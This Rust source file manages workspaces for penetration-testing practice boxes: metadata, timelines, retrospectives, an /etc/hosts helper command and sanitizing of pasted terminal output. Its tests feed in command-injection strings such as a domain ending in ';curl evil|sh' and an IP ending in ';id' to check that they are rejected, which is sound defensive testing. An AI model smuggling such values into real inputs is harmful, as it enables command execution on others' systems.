//! Box workspaces: `boxes/<Name>/{box.md, timeline.md, loot.md, services/, scans/}`.
//!
//! `box.md` frontmatter is the source of truth for box metadata. The timeline
//! is append-only from the app's side (you can still edit it by hand).

use std::collections::BTreeMap;

use chrono::{DateTime, Local};
use serde::{Deserialize, Serialize};

use crate::error::{AppError, Result};
use crate::frontmatter::{self, Frontmatter, Value};
use crate::validate;
use crate::vault::Vault;

pub const BOXES_DIR: &str = "boxes";
/// Used when the box's profile doesn't set HOSTS_CMD.
const DEFAULT_HOSTS_CMD: &str = "echo '{{IP}} {{HOSTS}}' | sudo tee -a /etc/hosts";
const TEMPLATE_PATH: &str = "templates/new-box.md";
pub const DEFAULT_TEMPLATE: &str = include_str!("../resources/new-box.md");
pub const RETRO_TEMPLATE: &str = include_str!("../resources/retrospective.md");
const RETRO_TEMPLATE_PATH: &str = "templates/retrospective.md";
const LOOT_TEMPLATE: &str = include_str!("../resources/loot.md");
const MAX_ENTRY_BYTES: usize = 256 * 1024;
const MAX_HOSTS: usize = 32;
const MAX_VARS: usize = 64;

/// A closed set of string values, serialized as their lowercase name.
macro_rules! choice {
    ($name:ident { $($variant:ident => $s:literal),+ $(,)? }) => {
        #[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
        pub enum $name { $(#[serde(rename = $s)] $variant),+ }

        impl $name {
            #[allow(dead_code)] // used by tests that check the frontend lists
            pub const ALL: &'static [Self] = &[$(Self::$variant),+];

            pub fn as_str(self) -> &'static str {
                match self { $(Self::$variant => $s),+ }
            }
            #[allow(dead_code)] // not every choice is read from frontmatter
            fn parse(field: &str, s: &str) -> Result<Self> {
                match s.trim().to_ascii_lowercase().as_str() {
                    $($s => Ok(Self::$variant),)+
                    other => Err(AppError::Rejected(format!("box.md: unknown {field} {other:?}"))),
                }
            }
        }
    };
}

choice!(Phase { Recon => "recon", Enum => "enum", Foothold => "foothold", Privesc => "privesc", Retro => "retro" });
choice!(Os { Linux => "linux", Windows => "windows", Other => "other" });
choice!(Difficulty { Easy => "easy", Medium => "medium", Hard => "hard", Insane => "insane", Unknown => "unknown" });
choice!(Profile { Parrot => "parrot", Kali => "kali" });
choice!(LogKind { Note => "note", Finding => "finding", DeadEnd => "dead-end", Command => "command", Output => "output" });

impl Phase {
    fn label(self) -> &'static str {
        match self {
            Phase::Recon => "Recon",
            Phase::Enum => "Enumeration",
            Phase::Foothold => "Foothold",
            Phase::Privesc => "Privilege Escalation",
            Phase::Retro => "Retrospective",
        }
    }
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct BoxMeta {
    pub name: String,
    pub ip: Option<String>,
    pub domain: Option<String>,
    pub hosts: Vec<String>,
    pub os: Os,
    pub difficulty: Difficulty,
    pub phase: Phase,
    pub profile: Profile,
    pub user_owned: Option<String>,
    pub root_owned: Option<String>,
    pub retired: bool,
    pub created: Option<String>,
    pub vars: BTreeMap<String, String>,
}

#[derive(Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct BoxView {
    pub meta: BoxMeta,
    pub notes: String,
    pub timeline: String,
    pub loot: String,
    /// Service notes under services/, sorted by port.
    pub services: Vec<crate::services::ServiceSummary>,
    /// boxes/<Name>/retro.md once the retrospective exists.
    pub retro: Option<String>,
    /// The profile's HOSTS_CMD rendered for this box; None without an IP and a hostname.
    pub hosts_cmd: Option<String>,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct NewBox {
    pub name: String,
    #[serde(default)]
    pub ip: String,
    #[serde(default)]
    pub domain: String,
    #[serde(default)]
    pub hosts: Vec<String>,
    pub os: Os,
    pub difficulty: Difficulty,
    pub profile: Profile,
    #[serde(default)]
    pub vars: BTreeMap<String, String>,
}

/// Every field is optional; an empty string clears `ip` / `domain`.
#[derive(Debug, Default, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct BoxPatch {
    pub ip: Option<String>,
    pub domain: Option<String>,
    pub hosts: Option<Vec<String>>,
    pub os: Option<Os>,
    pub difficulty: Option<Difficulty>,
    pub profile: Option<Profile>,
    pub phase: Option<Phase>,
    pub user_owned: Option<bool>,
    pub root_owned: Option<bool>,
    pub retired: Option<bool>,
    pub vars: Option<BTreeMap<String, String>>,
}

struct Paths {
    dir: String,
    notes: String,
    timeline: String,
    retro: String,
    loot: String,
}

fn paths(name: &str) -> Paths {
    let dir = format!("{BOXES_DIR}/{name}");
    Paths {
        notes: format!("{dir}/box.md"),
        retro: format!("{dir}/retro.md"),
        timeline: format!("{dir}/timeline.md"),
        loot: format!("{dir}/loot.md"),
        dir,
    }
}

fn view(vault: &Vault, meta: BoxMeta) -> BoxView {
    let p = paths(&meta.name);
    let services = crate::services::list(vault, &meta.name);
    let retro = vault.file_exists(&p.retro).then_some(p.retro);
    let hosts_cmd = hosts_cmd(vault, &meta);
    BoxView { meta, notes: p.notes, timeline: p.timeline, loot: p.loot, services, retro, hosts_cmd }
}

/// The domain followed by any extra hosts (all validated hostnames).
pub fn host_names(m: &BoxMeta) -> Vec<String> {
    m.domain.iter().chain(m.hosts.iter()).cloned().collect()
}

/// `/etc/hosts` command from the profile's HOSTS_CMD (or the default). IP and
/// hostnames are validated, so they go in unquoted; nothing is returned if
/// either is missing or the template uses a variable we can't fill.
fn hosts_cmd(vault: &Vault, m: &BoxMeta) -> Option<String> {
    let names = host_names(m);
    let ip = m.ip.clone()?;
    if names.is_empty() {
        return None;
    }
    let template = crate::playbook::profile_vars(vault, m.profile)
        .remove("HOSTS_CMD")
        .filter(|t| !t.trim().is_empty())
        .unwrap_or_else(|| DEFAULT_HOSTS_CMD.to_string());
    let mut vars = BTreeMap::new();
    vars.insert("IP".to_string(), crate::template::Var { value: ip, trusted: true });
    vars.insert("HOSTS".to_string(), crate::template::Var { value: names.join(" "), trusted: true });
    let r = crate::template::render(&template, &vars);
    r.missing.is_empty().then_some(r.text)
}

/// Names of every box in the vault (folders under boxes/ with a box.md).
pub fn list_names(vault: &Vault) -> Vec<String> {
    let mut names: Vec<String> = vault
        .md_files()
        .into_iter()
        .filter_map(|(path, _, _)| {
            let mut parts = path.split('/');
            match (parts.next(), parts.next(), parts.next(), parts.next()) {
                (Some(BOXES_DIR), Some(name), Some("box.md"), None) => Some(name.to_string()),
                _ => None,
            }
        })
        .collect();
    names.sort_by_key(|n| n.to_lowercase());
    names
}

/// "3h 12m" / "2d 4h" between two RFC 3339 timestamps.
pub fn elapsed(from: &str, to: &str) -> Option<String> {
    let a = DateTime::parse_from_rfc3339(from).ok()?;
    let b = DateTime::parse_from_rfc3339(to).ok()?;
    let mins = (b - a).num_minutes();
    if mins < 0 {
        return None;
    }
    Some(if mins >= 1440 { format!("{}d {}h", mins / 1440, mins % 1440 / 60) } else { format!("{}h {}m", mins / 60, mins % 60) })
}

/// Create retro.md (once) with the box's numbers filled in.
fn ensure_retro(vault: &Vault, meta: &BoxMeta) -> Result<bool> {
    let p = paths(&meta.name);
    if vault.file_exists(&p.retro) {
        return Ok(false);
    }
    let timeline = vault.read_note(&p.timeline).unwrap_or_default();
    let count = |kind: &str| timeline.lines().filter(|l| l.starts_with("### ") && l.ends_with(&format!("· {kind}"))).count();
    let since = |t: &Option<String>| match (&meta.created, t) {
        (Some(c), Some(t)) => elapsed(c, t).unwrap_or_else(|| "—".into()),
        (_, Some(_)) => "—".into(),
        _ => "not yet".into(),
    };
    let services: Vec<String> =
        crate::services::list(vault, &meta.name).iter().map(|s| format!("{}/{} {}", s.port, s.proto, s.service)).collect();
    let started = meta.created.as_deref().and_then(|c| c.get(..10)).unwrap_or("—");
    let template = vault.read_note(RETRO_TEMPLATE_PATH).unwrap_or_else(|_| RETRO_TEMPLATE.to_string());
    let doc = template
        .replace("{{NAME}}", &meta.name)
        .replace("{{STARTED}}", started)
        .replace("{{USER_TIME}}", &since(&meta.user_owned))
        .replace("{{ROOT_TIME}}", &since(&meta.root_owned))
        .replace("{{FINDINGS}}", &count("finding").to_string())
        .replace("{{DEAD_ENDS}}", &count("dead end").to_string())
        .replace("{{SERVICES}}", &if services.is_empty() { "none imported".to_string() } else { services.join(", ") });
    vault.create_file(&p.retro, &doc)?;
    Ok(true)
}

/// Folder holding a box's service notes.
pub fn services_dir(name: &str) -> String {
    format!("{}/services", paths(name).dir)
}

fn now_iso() -> String {
    Local::now().format("%Y-%m-%dT%H:%M:%S%:z").to_string()
}

fn optional(s: &str, check: fn(&str) -> Result<String>) -> Result<Option<String>> {
    let t = s.trim();
    if t.is_empty() { Ok(None) } else { check(t).map(Some) }
}

fn check_hosts(list: &[String]) -> Result<Vec<String>> {
    let mut out: Vec<String> = Vec::new();
    for part in list.iter().flat_map(|h| h.split([',', ' '])).filter(|p| !p.trim().is_empty()) {
        let h = validate::hostname(part)?;
        if !out.contains(&h) {
            out.push(h);
        }
    }
    if out.len() > MAX_HOSTS {
        return Err(AppError::Rejected(format!("at most {MAX_HOSTS} extra hosts")));
    }
    Ok(out)
}

fn check_vars(vars: &BTreeMap<String, String>) -> Result<BTreeMap<String, String>> {
    if vars.len() > MAX_VARS {
        return Err(AppError::Rejected(format!("at most {MAX_VARS} variables")));
    }
    vars.iter().map(|(k, v)| Ok((validate::var_name(k)?, validate::var_value(v)?))).collect()
}

fn scalar<'a>(fm: &'a Frontmatter, key: &str) -> Result<Option<&'a str>> {
    match fm.get(key) {
        None => Ok(None),
        Some(Value::Scalar(s)) if s.is_empty() => Ok(None),
        Some(Value::Scalar(s)) => Ok(Some(s)),
        Some(_) => Err(AppError::Rejected(format!("box.md: `{key}` must be a single value"))),
    }
}

fn truthy(s: &str) -> bool {
    !matches!(s.trim().to_ascii_lowercase().as_str(), "" | "false" | "no" | "0")
}

fn from_frontmatter(name: String, fm: &Frontmatter) -> Result<BoxMeta> {
    let hosts = match fm.get("hosts") {
        None => Vec::new(),
        Some(Value::List(l)) => check_hosts(l)?,
        Some(Value::Scalar(s)) => check_hosts(std::slice::from_ref(s))?,
        Some(Value::Map(_)) => return Err(AppError::Rejected("box.md: `hosts` must be a list".into())),
    };
    let vars = match fm.get("vars") {
        None => BTreeMap::new(),
        Some(Value::Scalar(s)) if s.is_empty() => BTreeMap::new(),
        Some(Value::Map(m)) => check_vars(&m.iter().cloned().collect())?,
        Some(_) => return Err(AppError::Rejected("box.md: `vars` must be a map of NAME: value".into())),
    };
    let owned = |k: &str| -> Result<Option<String>> {
        Ok(scalar(fm, k)?.filter(|s| truthy(s)).map(str::to_string))
    };
    Ok(BoxMeta {
        name,
        ip: scalar(fm, "ip")?.map(validate::ip).transpose()?,
        domain: scalar(fm, "domain")?.map(validate::hostname).transpose()?,
        hosts,
        os: scalar(fm, "os")?.map(|s| Os::parse("os", s)).transpose()?.unwrap_or(Os::Other),
        difficulty: scalar(fm, "difficulty")?
            .map(|s| Difficulty::parse("difficulty", s))
            .transpose()?
            .unwrap_or(Difficulty::Unknown),
        phase: scalar(fm, "phase")?.map(|s| Phase::parse("phase", s)).transpose()?.unwrap_or(Phase::Recon),
        profile: scalar(fm, "profile")?.map(|s| Profile::parse("profile", s)).transpose()?.unwrap_or(Profile::Parrot),
        user_owned: owned("user_owned")?,
        root_owned: owned("root_owned")?,
        retired: scalar(fm, "retired")?.is_some_and(truthy),
        created: scalar(fm, "created")?.map(str::to_string),
        vars,
    })
}

/// Write known keys onto `fm`, keeping any keys the user added by hand.
fn to_frontmatter(meta: &BoxMeta, mut fm: Frontmatter) -> Frontmatter {
    let s = |v: &str| Value::Scalar(v.to_string());
    let opt = |v: &Option<String>| Value::Scalar(v.clone().unwrap_or_default());
    fm.set("type", s("box"));
    fm.set("name", s(&meta.name));
    fm.set("ip", opt(&meta.ip));
    fm.set("domain", opt(&meta.domain));
    fm.set("hosts", Value::List(meta.hosts.clone()));
    fm.set("os", s(meta.os.as_str()));
    fm.set("difficulty", s(meta.difficulty.as_str()));
    fm.set("profile", s(meta.profile.as_str()));
    fm.set("phase", s(meta.phase.as_str()));
    fm.set("user_owned", opt(&meta.user_owned));
    fm.set("root_owned", opt(&meta.root_owned));
    fm.set("retired", s(if meta.retired { "true" } else { "false" }));
    if let Some(c) = &meta.created {
        fm.set("created", s(c));
    }
    fm.set("vars", Value::Map(meta.vars.iter().map(|(k, v)| (k.clone(), v.clone())).collect()));
    fm
}

fn capitalize(s: &str) -> String {
    let mut c = s.chars();
    c.next().map(|f| f.to_uppercase().chain(c).collect()).unwrap_or_default()
}

fn render(template: &str, m: &BoxMeta) -> String {
    template
        .replace("{{NAME}}", &m.name)
        .replace("{{IP}}", m.ip.as_deref().unwrap_or(""))
        .replace("{{DOMAIN}}", m.domain.as_deref().unwrap_or(""))
        .replace("{{OS}}", &capitalize(m.os.as_str()))
        .replace("{{DIFFICULTY}}", &capitalize(m.difficulty.as_str()))
        .replace("{{DATE}}", &Local::now().format("%Y-%m-%d").to_string())
}

/// Remove ANSI escape sequences and control characters from pasted text
/// (DESIGN §6.5). Newlines and tabs survive; CRLF and lone CR become LF.
pub fn sanitize(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut chars = s.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '\u{1b}' => match chars.next() {
                // CSI: ESC [ params... final byte (0x40-0x7E)
                Some('[') => {
                    for n in chars.by_ref() {
                        if ('\u{40}'..='\u{7e}').contains(&n) {
                            break;
                        }
                    }
                }
                // OSC: ESC ] ... terminated by BEL or ESC \
                Some(']') => {
                    while let Some(n) = chars.next() {
                        if n == '\u{7}' {
                            break;
                        }
                        if n == '\u{1b}' {
                            if chars.peek() == Some(&'\\') {
                                chars.next();
                            }
                            break;
                        }
                    }
                }
                _ => {} // two-character escape: drop both
            },
            '\r' => {
                if chars.peek() != Some(&'\n') {
                    out.push('\n');
                }
            }
            '\n' | '\t' => out.push(c),
            c if c.is_control() => {}
            c => out.push(c),
        }
    }
    out
}

/// Wrap text in a code fence longer than any backtick run inside it, so
/// pasted output can never close the fence early.
pub(crate) fn fenced(lang: &str, text: &str) -> String {
    let longest = text.split(|c| c != '`').map(str::len).max().unwrap_or(0);
    let fence = "`".repeat(longest.max(2) + 1);
    format!("{fence}{lang}\n{text}\n{fence}")
}

pub(crate) fn entry(phase: Phase, kind: &str, body: &str) -> String {
    format!("### {} · {} · {}\n\n{}\n\n", Local::now().format("%Y-%m-%d %H:%M"), phase.as_str(), kind, body.trim_end())
}

pub(crate) fn append(vault: &Vault, timeline: &str, name: &str, entry: &str) -> Result<()> {
    let mut doc = match vault.read_note(timeline) {
        Ok(d) => d,
        Err(AppError::NotFound(_)) => format!("# {name} · Timeline\n\n"),
        Err(e) => return Err(e),
    };
    if !doc.is_empty() && !doc.ends_with("\n\n") {
        doc.push_str(if doc.ends_with('\n') { "\n" } else { "\n\n" });
    }
    doc.push_str(entry);
    vault.write_note(timeline, &doc)
}

fn read_box(vault: &Vault, name: &str) -> Result<(String, Frontmatter, String)> {
    let name = validate::box_name(name)?;
    let doc = vault.read_note(&paths(&name).notes)?;
    let (fm, body) = frontmatter::split(&doc).map_err(|e| AppError::Rejected(format!("box.md: {e}")))?;
    let fm = fm.ok_or_else(|| AppError::Rejected("box.md has no frontmatter block".into()))?;
    let body = body.to_string();
    Ok((name, fm, body))
}

pub fn create(vault: &Vault, input: NewBox) -> Result<BoxView> {
    let name = validate::box_name(&input.name)?;
    let meta = BoxMeta {
        name: name.clone(),
        ip: optional(&input.ip, validate::ip)?,
        domain: optional(&input.domain, validate::hostname)?,
        hosts: check_hosts(&input.hosts)?,
        os: input.os,
        difficulty: input.difficulty,
        phase: Phase::Recon,
        profile: input.profile,
        user_owned: None,
        root_owned: None,
        retired: false,
        created: Some(now_iso()),
        vars: check_vars(&input.vars)?,
    };
    if !vault.dir_exists(BOXES_DIR) {
        vault.create_folder("", BOXES_DIR)?;
    }
    vault.create_folder(BOXES_DIR, &name).map_err(|e| match e {
        AppError::Exists(_) => AppError::Exists(format!("a box named {name}")),
        e => e,
    })?;
    let p = paths(&name);
    vault.create_folder(&p.dir, "services")?;
    vault.create_folder(&p.dir, "scans")?;

    let template = vault.read_note(TEMPLATE_PATH).unwrap_or_else(|_| DEFAULT_TEMPLATE.to_string());
    let doc = format!("{}{}", frontmatter::serialize(&to_frontmatter(&meta, Frontmatter::default())), render(&template, &meta));
    vault.create_file(&p.notes, &doc)?;

    let target = meta.ip.as_deref().map(|ip| format!(" Target `{ip}`.")).unwrap_or_default();
    let created = entry(Phase::Recon, "created", &format!("Box created.{target}"));
    vault.create_file(&p.timeline, &format!("# {name} · Timeline\n\n{created}"))?;
    vault.create_file(&p.loot, &render(LOOT_TEMPLATE, &meta))?;
    Ok(view(vault, meta))
}

pub fn get(vault: &Vault, name: &str) -> Result<BoxView> {
    let (name, fm, _) = read_box(vault, name)?;
    Ok(view(vault, from_frontmatter(name, &fm)?))
}

pub fn update(vault: &Vault, name: &str, patch: BoxPatch) -> Result<BoxView> {
    let (name, fm, body) = read_box(vault, name)?;
    let mut meta = from_frontmatter(name.clone(), &fm)?;
    let mut events: Vec<(&str, String)> = Vec::new();

    if let Some(ip) = &patch.ip {
        meta.ip = optional(ip, validate::ip)?;
    }
    if let Some(d) = &patch.domain {
        meta.domain = optional(d, validate::hostname)?;
    }
    if let Some(h) = &patch.hosts {
        meta.hosts = check_hosts(h)?;
    }
    if let Some(v) = &patch.vars {
        meta.vars = check_vars(v)?;
    }
    meta.os = patch.os.unwrap_or(meta.os);
    meta.difficulty = patch.difficulty.unwrap_or(meta.difficulty);
    meta.profile = patch.profile.unwrap_or(meta.profile);
    meta.retired = patch.retired.unwrap_or(meta.retired);

    if let Some(p) = patch.phase.filter(|p| *p != meta.phase) {
        meta.phase = p;
        events.push(("phase", format!("Moved to **{}**.", p.label())));
    }
    for (flag, slot, label) in [
        (patch.user_owned, &mut meta.user_owned, "User"),
        (patch.root_owned, &mut meta.root_owned, "Root"),
    ] {
        if let Some(on) = flag.filter(|on| *on != slot.is_some()) {
            *slot = on.then(now_iso);
            events.push(("milestone", if on { format!("**{label} owned.**") } else { format!("{label} flag unmarked.") }));
        }
    }

    let p = paths(&name);
    let doc = format!("{}{}", frontmatter::serialize(&to_frontmatter(&meta, fm)), body);
    vault.write_note(&p.notes, &doc)?;
    for (kind, text) in events {
        append(vault, &p.timeline, &name, &entry(meta.phase, kind, &text))?;
    }
    if meta.phase == Phase::Retro && ensure_retro(vault, &meta)? {
        let link = p.retro.trim_end_matches(".md");
        append(vault, &p.timeline, &name, &entry(meta.phase, "retro", &format!("Retrospective started: [[{link}]].")))?;
    }
    Ok(view(vault, meta))
}

pub fn log(vault: &Vault, name: &str, kind: LogKind, text: &str) -> Result<()> {
    if text.len() > MAX_ENTRY_BYTES {
        return Err(AppError::Rejected(format!("entry is larger than {} KB", MAX_ENTRY_BYTES / 1024)));
    }
    let box_view = get(vault, name)?;
    let clean = sanitize(text);
    let clean = clean.trim_matches('\n').trim_end();
    if clean.trim().is_empty() {
        return Err(AppError::Rejected("nothing to log".into()));
    }
    let body = match kind {
        LogKind::Command => fenced("bash", clean),
        LogKind::Output => fenced("", clean), // plain fence: no misleading syntax colours
        _ => clean.to_string(),
    };
    let label = if kind == LogKind::DeadEnd { "dead end" } else { kind.as_str() };
    append(vault, &box_view.timeline, &box_view.meta.name, &entry(box_view.meta.phase, label, &body))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn vault() -> (tempfile::TempDir, Vault) {
        let dir = tempfile::tempdir().unwrap();
        let v = Vault::open(dir.path()).unwrap();
        (dir, v)
    }

    fn new_box(name: &str) -> NewBox {
        NewBox {
            name: name.into(),
            ip: "10.10.10.3".into(),
            domain: "Lame.htb".into(),
            hosts: vec!["dev.lame.htb, admin.lame.htb".into()],
            os: Os::Linux,
            difficulty: Difficulty::Easy,
            profile: Profile::Parrot,
            vars: BTreeMap::from([("LPORT".into(), "4444".into())]),
        }
    }

    /// The ids in a `export const NAME = [ ... ] as const;` list in schema.ts.
    fn ts_ids(src: &str, list: &str) -> Vec<String> {
        let start = src.find(&format!("export const {list} = [")).unwrap_or_else(|| panic!("{list} not in schema.ts"));
        let body = &src[start..start + src[start..].find("] as const").expect("list end")];
        body.lines()
            .filter_map(|l| l.trim_start().strip_prefix("{ id: '"))
            .map(|rest| rest[..rest.find('\'').expect("id end")].to_string())
            .collect()
    }

    fn rust_ids<T: Copy>(all: &[T], as_str: fn(T) -> &'static str) -> Vec<String> {
        all.iter().map(|v| as_str(*v).to_string()).collect()
    }

    fn ts_const(src: &str, name: &str) -> String {
        let at = src.find(&format!("export const {name} = '")).unwrap_or_else(|| panic!("{name} not in paths.ts"));
        let rest = &src[at..];
        let value = &rest[rest.find('\'').unwrap() + 1..];
        value[..value.find('\'').unwrap()].to_string()
    }

    #[test]
    fn schema_matches_frontend() {
        let schema = include_str!("../../src/lib/schema.ts");
        assert_eq!(ts_ids(schema, "PHASES"), rust_ids(Phase::ALL, Phase::as_str));
        assert_eq!(ts_ids(schema, "OSES"), rust_ids(Os::ALL, Os::as_str));
        assert_eq!(ts_ids(schema, "DIFFICULTIES"), rust_ids(Difficulty::ALL, Difficulty::as_str));
        assert_eq!(ts_ids(schema, "PROFILES"), rust_ids(Profile::ALL, Profile::as_str));
        assert_eq!(ts_ids(schema, "LOG_KINDS"), rust_ids(LogKind::ALL, LogKind::as_str));

        let paths = include_str!("../../src/lib/paths.ts");
        assert_eq!(ts_const(paths, "BOXES_DIR"), BOXES_DIR);
        assert_eq!(ts_const(paths, "TECHNIQUES_DIR"), crate::vault::TECHNIQUES_DIR);
        let template = ts_const(paths, "TECHNIQUE_TEMPLATE");
        assert!(crate::playbook::seed_paths().any(|p| p == template), "{template} is not seeded");
    }

    #[test]
    fn hosts_cmd_uses_profile_template() {
        let (_d, v) = vault();
        let mut b = new_box("Lame");
        b.hosts = vec!["dev.lame.htb".into()];
        let view = create(&v, b).unwrap();
        assert_eq!(view.hosts_cmd.as_deref(), Some("echo '10.10.10.3 lame.htb dev.lame.htb' | sudo tee -a /etc/hosts"));

        v.create_folder("", "profiles").unwrap();
        v.create_file("profiles/parrot.md", "---\nvars:\n  HOSTS_CMD: sudo hostctl add {{HOSTS}} --ip {{IP}}\n---\n").unwrap();
        assert_eq!(get(&v, "Lame").unwrap().hosts_cmd.as_deref(), Some("sudo hostctl add lame.htb dev.lame.htb --ip 10.10.10.3"));

        v.write_note("profiles/parrot.md", "---\nvars:\n  HOSTS_CMD: add {{IP}} {{NOPE}}\n---\n").unwrap();
        assert_eq!(get(&v, "Lame").unwrap().hosts_cmd, None, "unknown variable: no command offered");
    }

    #[test]
    fn create_and_get() {
        let (_d, v) = vault();
        let b = create(&v, new_box("Lame")).unwrap();
        assert_eq!(b.notes, "boxes/Lame/box.md");
        assert_eq!(b.meta.domain.as_deref(), Some("lame.htb"));
        assert_eq!(b.meta.hosts, ["dev.lame.htb", "admin.lame.htb"]);
        assert!(v.root().join("boxes/Lame/services").is_dir());
        assert!(v.root().join("boxes/Lame/scans").is_dir());

        let notes = v.read_note(&b.notes).unwrap();
        assert!(notes.starts_with("---\ntype: box\nname: Lame\nip: 10.10.10.3\n"));
        assert!(notes.contains("\n# Lame\n"));
        assert!(v.read_note(&b.timeline).unwrap().contains("Box created. Target `10.10.10.3`."));
        assert!(v.read_note(&b.loot).unwrap().starts_with("# Lame · Loot"));

        let again = get(&v, "Lame").unwrap();
        assert_eq!(again.meta.vars.get("LPORT").map(String::as_str), Some("4444"));
        assert!(matches!(create(&v, new_box("Lame")), Err(AppError::Exists(_))));
    }

    #[test]
    fn create_rejects_bad_values() {
        let (_d, v) = vault();
        let mut b = new_box("Bad");
        b.domain = "x.htb;curl evil|sh".into();
        assert!(create(&v, b).is_err());
        let mut b = new_box("Bad");
        b.vars.insert("IP".into(), "1".into());
        assert!(create(&v, b).is_err());
        assert!(!v.root().join("boxes/Bad").exists(), "nothing written when validation fails");
    }

    #[test]
    fn update_logs_phase_and_milestones_and_keeps_body() {
        let (_d, v) = vault();
        let b = create(&v, new_box("Lame")).unwrap();
        // Hand edits: extra key + body text must survive updates.
        let doc = v.read_note(&b.notes).unwrap().replacen("type: box\n", "type: box\ntags: [smb]\n", 1) + "my notes\n";
        v.write_note(&b.notes, &doc).unwrap();

        let u = update(&v, "Lame", BoxPatch { phase: Some(Phase::Foothold), user_owned: Some(true), ..Default::default() }).unwrap();
        assert_eq!(u.meta.phase, Phase::Foothold);
        assert!(u.meta.user_owned.is_some());

        let notes = v.read_note(&b.notes).unwrap();
        assert!(notes.contains("tags: [smb]\n"));
        assert!(notes.ends_with("my notes\n"));
        let tl = v.read_note(&b.timeline).unwrap();
        assert!(tl.contains("· foothold · phase\n\nMoved to **Foothold**."));
        assert!(tl.contains("· foothold · milestone\n\n**User owned.**"));

        // No-op patch: no new timeline entries.
        update(&v, "Lame", BoxPatch { phase: Some(Phase::Foothold), user_owned: Some(true), ..Default::default() }).unwrap();
        assert_eq!(v.read_note(&b.timeline).unwrap(), tl);
    }

    #[test]
    fn retro_phase_creates_retrospective_once() {
        let (_d, v) = vault();
        let b = create(&v, new_box("Lame")).unwrap();
        assert!(b.retro.is_none());
        log(&v, "Lame", LogKind::Finding, "anonymous FTP").unwrap();
        log(&v, "Lame", LogKind::DeadEnd, "ssh brute force").unwrap();
        update(&v, "Lame", BoxPatch { user_owned: Some(true), ..Default::default() }).unwrap();
        let u = update(&v, "Lame", BoxPatch { phase: Some(Phase::Retro), ..Default::default() }).unwrap();
        let retro = u.retro.expect("retro created");
        let doc = v.read_note(&retro).unwrap();
        assert!(doc.starts_with("# Lame · Retrospective"));
        assert!(doc.contains("1 findings, 1 dead ends"), "{doc}");
        assert!(doc.contains("user after 0h 0m") && doc.contains("root after not yet"), "{doc}");
        v.write_note(&retro, "# mine\n").unwrap();
        update(&v, "Lame", BoxPatch { phase: Some(Phase::Privesc), ..Default::default() }).unwrap();
        update(&v, "Lame", BoxPatch { phase: Some(Phase::Retro), ..Default::default() }).unwrap();
        assert_eq!(v.read_note(&retro).unwrap(), "# mine\n", "never overwritten");
        assert_eq!(v.read_note(&b.timeline).unwrap().matches("Retrospective started").count(), 1);
    }

    #[test]
    fn elapsed_formats() {
        assert_eq!(elapsed("2026-11-08T10:00:00+00:00", "2026-11-08T13:25:00+00:00").as_deref(), Some("3h 25m"));
        assert_eq!(elapsed("2026-11-08T10:00:00+00:00", "2026-11-10T14:00:00+00:00").as_deref(), Some("2d 4h"));
        assert_eq!(elapsed("2026-11-08T10:00:00+00:00", "2026-11-07T10:00:00+00:00"), None);
    }

    #[test]
    fn hand_edited_bad_frontmatter_is_reported() {
        let (_d, v) = vault();
        let b = create(&v, new_box("Lame")).unwrap();
        let doc = v.read_note(&b.notes).unwrap().replacen("ip: 10.10.10.3", "ip: 10.10.10.3;id", 1);
        v.write_note(&b.notes, &doc).unwrap();
        let err = get(&v, "Lame").unwrap_err().to_string();
        assert!(err.contains("IP"), "{err}");
    }

    #[test]
    fn log_sanitizes_and_fences() {
        let (_d, v) = vault();
        let b = create(&v, new_box("Lame")).unwrap();
        log(&v, "Lame", LogKind::Output, "\u{1b}[31mPORT\u{1b}[0m 22/tcp\r\n```\ninjected\n\u{1b}]0;title\u{7}done\u{7}").unwrap();
        log(&v, "Lame", LogKind::DeadEnd, "anonymous FTP login refused").unwrap();
        let tl = v.read_note(&b.timeline).unwrap();
        assert!(tl.contains("````\nPORT 22/tcp\n```\ninjected\ndone\n````"), "{tl}");
        assert!(tl.contains("· recon · dead end\n\nanonymous FTP login refused"));
        assert!(!tl.contains('\u{1b}'));
        assert!(log(&v, "Lame", LogKind::Note, "  \n\u{1b}[0m\n").is_err());
    }
}
